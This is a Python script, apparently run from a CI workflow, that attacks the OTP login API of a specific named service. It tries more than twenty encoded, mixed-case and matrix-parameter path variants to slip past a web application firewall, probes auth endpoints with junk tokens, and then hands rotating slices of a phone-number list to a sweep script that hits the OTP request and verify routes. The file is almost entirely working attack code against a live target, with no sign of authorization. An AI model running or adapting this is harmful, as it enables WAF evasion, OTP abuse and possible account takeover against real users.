#!/usr/bin/env python3
"""R6 relay v3 (matrix-param WAF bypass, P228/P230):
  probes hosts/app-ids/path-forms; if any reaches app level -> sweep a rotating slice (SLICE_K=12).
  Rotation persisted in out/rot.txt (committed by workflow). Slice passed via out/slice.txt + PHONES_FILE.
"""
import json, time, uuid, urllib.request, urllib.error, os, subprocess, sys

BASE = "https://api.2bb2.io"
UA = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148"
PROBE_BODY = {"data": {"channel": "PHONE", "value": "+961 70 000123", "purpose": "LOGIN"}}
SLICE_K = int(os.environ.get("SLICE_K", "32"))

# (base, req_path, ver_path, label, app_id, platform)
def _pad(n):
    return "A" * n
CANDS = [

    # v5: single percent-encoding / double-slash / case candidates (WAF raw-vs-decoded asymmetry test)
    (BASE, "/api/v2/auth/%6ftp/request", "/api/v2/auth/%6ftp/verify", "enc_o_auth", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth/o%74p/request", "/api/v2/auth/o%74p/verify", "enc_t_auth", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth/%6f%74%70/request", "/api/v2/auth/%6f%74%70/verify", "enc_otp_all", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth/ot%70/request", "/api/v2/auth/ot%70/verify", "enc_p_auth", "io.bb2.client", "ios"),
    (BASE, "/api/v2/%61uth/otp/request", "/api/v2/%61uth/otp/verify", "enc_auth_a", "io.bb2.client", "ios"),
    (BASE, "/api/v2/%61%75%74%68/otp/request", "/api/v2/%61%75%74%68/otp/verify", "enc_auth_all", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth%2Fotp/request", "/api/v2/auth%2Fotp/verify", "enc_slash", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth/otp%2Frequest", "/api/v2/auth/otp%2Fverify", "enc_otpslash", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth//otp/request", "/api/v2/auth//otp/verify", "dslash", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth/%2e/otp/request", "/api/v2/auth/%2e/otp/verify", "dotseg", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth%5Cotp/request", "/api/v2/auth%5Cotp/verify", "bslash", "io.bb2.client", "ios"),
    (BASE, "/API/v2/auth/otp/request", "/API/v2/auth/otp/verify", "upper_api", "io.bb2.client", "ios"),
    (BASE, "/api/v2/Auth/otp/request", "/api/v2/Auth/otp/verify", "cap_auth", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth/OTP/request", "/api/v2/auth/OTP/verify", "upper_otp", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth;x=1/otp/request", "/api/v2/auth;x=1/otp/verify", "semi_auth", "io.bb2.client", "ios"),
    (BASE, "/api/v2/%2561uth/otp/request", "/api/v2/%2561uth/otp/verify", "dbl2_auth_a", "io.bb2.client", "ios"),
    (BASE, "/api/v2/%2561%2575%2574%2568/otp/request", "/api/v2/%2561%2575%2574%2568/otp/verify", "dbl2_auth_all", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth/%256ftp/request", "/api/v2/auth/%256ftp/verify", "dbl2_otp_o", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth/%256f%2574%2570/request", "/api/v2/auth/%256f%2574%2570/verify", "dbl2_otp_all", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth%3Bx=1/otp/request", "/api/v2/auth%3Bx=1/otp/verify", "encsemi_auth", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth/otp%3Bx=1/request", "/api/v2/auth/otp%3Bx=1/verify", "encsemi_otp", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth/otp;x=1/request", "/api/v2/auth/otp;x=1/verify", "semi_x1", "io.bb2.client", "ios"),
]

def call(method, path, body=None, timeout=25, base=None, app=None, plat=None, extra=None):
    h = {"X-App-Id": app or "io.bb2.client", "X-Country-Code": "LB", "X-Device-Id": str(uuid.uuid4()),
         "Client-Platform": plat or "ios", "X-App-Version": "3.2.1", "Accept": "application/json",
         "User-Agent": UA, "Accept-Language": "en-LB,en;q=0.9"}
    if extra: h.update(extra)
    data = None
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    req = urllib.request.Request((base or BASE) + path, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(4000).decode("utf-8", "replace"), round(time.time() - t0, 2)
    except urllib.error.HTTPError as e:
        return e.code, e.read(4000).decode("utf-8", "replace"), round(time.time() - t0, 2)
    except Exception as e:
        return 0, str(e)[:200], round(time.time() - t0, 2)

def is_waf(code, resp):
    r = (resp or "").lstrip()
    return code == 403 and not r.startswith("{")

def main():
    os.makedirs("out", exist_ok=True)
    runid = os.environ.get("GITHUB_RUN_ID", "local")
    try: ip = urllib.request.urlopen("https://api.ipify.org", timeout=10).read().decode()
    except Exception: ip = "?"
    tsf = time.strftime("%FT%TZ", time.gmtime())
    pfile = "out/otpprobe-%s.jsonl" % runid
    def w(rec):
        rec = dict(rec, ip=ip, ts=tsf)
        with open(pfile, "a") as f: f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        print("PROBE", json.dumps(rec, ensure_ascii=False)[:320], flush=True)

    c, r, d = call("GET", "/api/v2/cms/countries")
    w({"name": "control_cms", "status": c, "resp": r[:300], "dt": d})
    c0, r0, d0 = call("POST", "/api/v2/auth/otp/request", PROBE_BODY)
    w({"name": "control_oldpath", "status": c0, "resp": r0[:300], "dt": d0})
    time.sleep(0.6)

    # v5 info probes: WAF status of non-otp auth routes + io.bb2.dragon junk-auth @PermitAll surface
    for nm, m, p, body, app, plat, extra in [
        ("info_refresh", "POST", "/api/v2/auth/refresh", {"data": {"refreshToken": "x"}}, "io.bb2.client", "ios", None),
        ("info_dp_recv", "GET", "/api/v2/auth/device-pair/abc123/recv", None, "io.bb2.client", "ios", None),
        ("info_dp_send", "POST", "/api/v2/auth/device-pair/abc123/send", {"data": {"payload": "x"}}, "io.bb2.client", "ios", None),
        ("info_me", "GET", "/api/v2/auth/me", None, "io.bb2.client", "ios", None),
        ("info_users_me", "GET", "/api/v2/auth/users/me", None, "io.bb2.client", "ios", None),
        ("info_dragon_ann_bearer", "GET", "/api/v2/cms/announcements", None, "io.bb2.dragon", "web", {"Authorization": "Bearer junk"}),
        ("info_dragon_pages_bearer", "GET", "/api/v2/cms/pages", None, "io.bb2.dragon", "web", {"Authorization": "Bearer junk"}),
        ("info_dragon_articles_sid", "GET", "/api/v2/cms/articles", None, "io.bb2.dragon", "web", {"X-Session-Id": "junk"}),
        ("info_dragon_rates_bearer", "GET", "/api/v2/cms/token-rates", None, "io.bb2.dragon", "web", {"Authorization": "Bearer junk"}),
        ("info_dragon_countries_bearer", "GET", "/api/v2/cms/countries", None, "io.bb2.dragon", "web", {"Authorization": "Bearer junk"}),
        ("info_otp_verify", "POST", "/api/v2/auth/otp/verify", {"data": {"verification_id": "00000000-0000-0000-0000-000000000000", "code": "000000"}}, "io.bb2.client", "ios", None),
        ("info_register", "POST", "/api/v2/auth/register", {"data": {"channel": "PHONE", "value": "+961 70 000123", "verification_id": "00000000-0000-0000-0000-000000000000"}}, "io.bb2.client", "ios", None),
        ("info_refresh_snake", "POST", "/api/v2/auth/refresh", {"data": {"refresh_token": "x"}}, "io.bb2.client", "ios", None),
        ("info_dragon_ann_basic", "GET", "/api/v2/cms/announcements", None, "io.bb2.dragon", "web", {"Authorization": "Basic x"}),
        ("info_dragon_ann_raw", "GET", "/api/v2/cms/announcements", None, "io.bb2.dragon", "web", {"Authorization": "x"}),
        ("info_dragon_ann_bearer_empty", "GET", "/api/v2/cms/announcements", None, "io.bb2.dragon", "web", {"Authorization": "Bearer "}),
        ("info_dragon_ann_bearer_lc", "GET", "/api/v2/cms/announcements", None, "io.bb2.dragon", "web", {"Authorization": "bearer junk"}),
        ("info_dragon_hubs_noauth", "GET", "/api/v2/cms/hubs", None, "io.bb2.dragon", "web", None),
        ("info_dragon_recv_bearer", "GET", "/api/v2/auth/device-pair/abc123/recv", None, "io.bb2.dragon", "web", {"Authorization": "Bearer junk"}),
    ]:
        c, r, d = call(m, p, body, app=app, plat=plat, extra=extra)
        w({"name": nm, "status": c, "waf": is_waf(c, r), "resp": r[:300], "dt": d})
        time.sleep(0.4)

    chosen = None; first = None
    for base, reqp, verp, label, app, plat in CANDS:
        c, r, d = call("POST", reqp, PROBE_BODY, base=base, app=app, plat=plat)
        waf = is_waf(c, r)
        w({"name": "mtx_" + label, "status": c, "waf": waf, "resp": r[:400], "dt": d,
           "base": base, "path": reqp[:100], "plen": len(reqp), "app": app})
        if first is None: first = (c, r, base, reqp, app, plat)
        html400 = (c == 400 and "<html" in (r or "").lower())
        biz = (not waf) and (not html400) and (c in (200, 201, 202, 400, 401, 409, 429) or (c == 403 and (r or "").lstrip().startswith("{")))
        if biz:
            chosen = (c, r, base, reqp, verp, label, app, plat)
            break
        time.sleep(0.6)

    if chosen:
        c, r, base, reqp, verp, label, app, plat = chosen
        w({"status": c, "base": base, "path": reqp[:100], "plen": len(reqp), "verify_path": verp[:100], "bypass": label,
           "app": app, "resp": r[:600]})
        try: rot = int(open("out/rot.txt").read().strip())
        except Exception: rot = 0
        phones = [l.strip() for l in open("phones.txt") if l.strip() and not l.startswith("#")]
        n = len(phones); K = min(SLICE_K, n)
        start = (rot * K) % n
        sel = [phones[(start + i) % n] for i in range(K)]
        open("out/slice.txt", "w").write("\n".join(sel) + "\n")
        print("MATRIX_OPEN -> sweep slice rot=%d start=%d k=%d via %s %s" % (rot, start, K, label, c), flush=True)
        env = dict(os.environ, OTP_REQ_PATH=reqp, OTP_VER_PATH=verp, OTP_BASE=base, OTP_APP=app,
                   OTP_PLAT=plat, PHONES_FILE="out/slice.txt")
        try:
            subprocess.run([sys.executable, "scripts/sweep.py", "0", "1", "0.5"], timeout=1800, env=env)
        except Exception as e:
            print("SWEEP_ERR", e, flush=True)
        open("out/rot.txt", "w").write(str(rot + 1) + "\n")
    else:
        c, r, base, reqp, app, plat = first or (c0, r0, BASE, "/api/v2/auth/otp/request", "io.bb2.client", "ios")
        w({"status": c, "base": base, "path": reqp[:100], "plen": len(reqp), "bypass": None, "resp": (r or "")[:600]})
        print("MATRIX_CLOSED (all waf)", c, flush=True)
    print("CHECK50_DONE", flush=True)

if __name__ == "__main__":
    main()
